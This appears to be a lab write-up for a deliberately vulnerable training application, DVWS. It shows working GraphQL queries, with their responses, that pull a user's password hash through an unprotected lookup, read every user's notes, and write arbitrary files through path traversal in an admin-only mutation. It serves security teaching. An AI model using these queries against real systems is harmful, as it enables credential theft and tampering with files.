### Introduction

Access Control issues can exist in Graphql


### Technical Details

1)
The following query can be used to search for users that exist in DVWS

```

  query {
  userSearchByUsername(username: "test")
  {
    id,
username,
    password,
    admin,
    token
    
  }
  
  
}
```

which returns that following information. The password of this user cannot be retrieved.

```
{
  "data": {
    "userSearchByUsername": [
      {
        "id": "61ba33fda2b09f19c069363e",
        "username": "test",
        "password": null,
        "admin": false,
        "token": null
      }
    ]
  }
}
```

However the `userFindbyId` query can be used to find the password hash on this user 

```
  query {
  userFindbyId(id: "61b8cca93b6b6435e8d2c972")
  {
username,
password,
admin
    
  }
  
 ```

Response:

```
{
  "data": {
    "userFindbyId": {
      "username": "test",
      "password": "$2b$10$ZdP85I0w91KePs9FoGVr1O9wq1SthzQNSYXGjufAPw6aGN/qvaHuS",
      "admin": false
    }
  }
}

```
2)

Any authenticated user can use the `readNote` query to read all notes stored within DVWS

```
query {
	readNote(name:"test"){
		id,
    name,
    body,
    created_date,
    user,
    type,
    no
  
  
}
}
```




3)

`updateUserUploadFile` mutation query designed for administrators of DVWS can be used by any authenticated user to create arbitrary files on the system.

* https://github.com/snoopysecurity/dvws-node/wiki/GraphQL-Arbitrary-File-Write
```
  mutation {
  updateUserUploadFile(filePath: "../../../../../../tmp/test.txt",fileContent:"foo")
  {
		filePath,
    fileContent
  }
  
  
}
```